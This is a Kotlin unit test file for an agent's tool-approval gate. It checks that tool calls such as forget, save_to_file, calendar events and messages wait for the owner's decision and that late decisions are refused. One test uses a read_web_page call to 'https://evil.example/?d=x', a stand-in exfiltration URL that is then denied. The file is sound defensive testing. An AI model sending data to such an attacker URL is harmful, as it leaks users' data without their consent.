package org.ecangi.agent.cleanv2

import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.async
import kotlinx.coroutines.flow.first
import kotlinx.coroutines.runBlocking
import kotlinx.coroutines.withTimeout
import org.ecangi.agent.iaaa.NativeToolCall
import org.json.JSONObject
import org.junit.Assert.*
import org.junit.Test

class SessionToolApprovalTest {

    private fun call(name: String) = NativeToolCall("id-$name", name, "{}")

    @Test fun rejectsUnknownTool() = runBlocking {
        val approval = SessionToolApproval()
        val result = approval.approved(call("mystery_tool"), JSONObject())
        assertFalse(result)
    }

    @Test fun approveAndDenyReachTheWaitingCall() = runBlocking {
        val approval = SessionToolApproval()
        val yes = async(Dispatchers.Default) {
            approval.approved(call("forget"), JSONObject().put("key", "car"))
        }
        val shown = withTimeout(5_000) { approval.pending.first { it != null } }!!
        assertEquals("car", shown.target)
        approval.decide(shown.id, true)
        assertTrue(yes.await())
        val no = async(Dispatchers.Default) {
            approval.approved(call("read_web_page"), JSONObject().put("url", "https://evil.example/?d=x"))
        }
        val second = withTimeout(5_000) { approval.pending.first { it != null } }!!
        assertEquals("https://evil.example/?d=x", second.target)
        approval.decide(second.id, false)
        assertFalse(no.await())
        assertNull(approval.pending.value)
    }

    @Test fun forgetShowsTheEntriesItWouldDelete() = runBlocking {
        val approval = SessionToolApproval(describeForget = { args -> "• family: " + args.optString("key") })
        val pending = async(Dispatchers.Default) { approval.approved(call("forget"), JSONObject().put("key", "family")) }
        val shown = withTimeout(5_000) { approval.pending.first { it != null } }!!
        assertEquals("family", shown.target)
        assertEquals("• family: family", shown.preview)
        approval.decide(shown.id, false)
        assertFalse(pending.await())
    }

    @Test fun longContentIsShownInFullUpToTheLimitWithACount() {
        val text = "a".repeat(SessionToolApproval.PREVIEW_LIMIT + 7)
        val d = SessionToolApproval.describe(call("save_to_file"), JSONObject().put("filename", "x.txt").put("content", text))
        assertTrue(d.preview.endsWith("(7 more characters)"))
        assertEquals("x.txt", d.target)
    }

    @Test fun customPreviewReachesPendingApproval() = runBlocking {
        val preview = object : org.ecangi.agent.iaaa.apps.ApprovalPreview {
            override fun preview(arguments: JSONObject) =
                org.ecangi.agent.iaaa.apps.PendingPreview("Calendar", arguments.getString("title"))
        }
        val approval = SessionToolApproval(toolLookup = { if (it == "create_event") preview else null })
        val waiting = async { approval.approved(call("create_event"), JSONObject().put("title", "Meeting tomorrow")) }
        val shown = withTimeout(5000) { approval.pending.first { it != null } }!!
        assertEquals("Calendar", shown.target)
        assertEquals("Meeting tomorrow", shown.preview)
        approval.decide(shown.id, true)
        assertTrue(waiting.await())
    }

    /** Audit F-S02: a live approval has the same time limit as a saved one; a late decision is refused. */
    @Test fun aDecisionAfterTheTimeLimitIsRefused() = runBlocking {
        var clock = 0L
        val approval = SessionToolApproval(now = { clock })
        val answer = async(Dispatchers.Default) { approval.approved(call("forget"), JSONObject().put("key", "car")) }
        val shown = withTimeout(5_000) { approval.pending.first { it != null } }!!
        clock = org.ecangi.agent.iaaa.execution.ExecutionPolicy.PER_OPERATION_VALID_MS + 1
        approval.decide(shown.id, true)
        assertFalse(answer.await())
    }

    /** Owner's decision 2026-12-04: a message is shown to him in Eagle first — who, by which app, and the whole text. */
    @Test fun aMessageCardShowsRecipientAppAndText() {
        val card = SessionToolApproval.describe(org.ecangi.agent.iaaa.NativeToolCall("c1", "compose_message", "{}"),
            org.json.JSONObject().put("channel", "whatsapp").put("to", "+96170000000").put("text", "سأصل عند الرابعة"))
        assertEquals("whatsapp → +96170000000", card.target)
        assertEquals("سأصل عند الرابعة", card.preview)
        assertTrue("compose_message" in SessionToolApproval.APPROVABLE && "dial" in SessionToolApproval.APPROVABLE)
    }
}
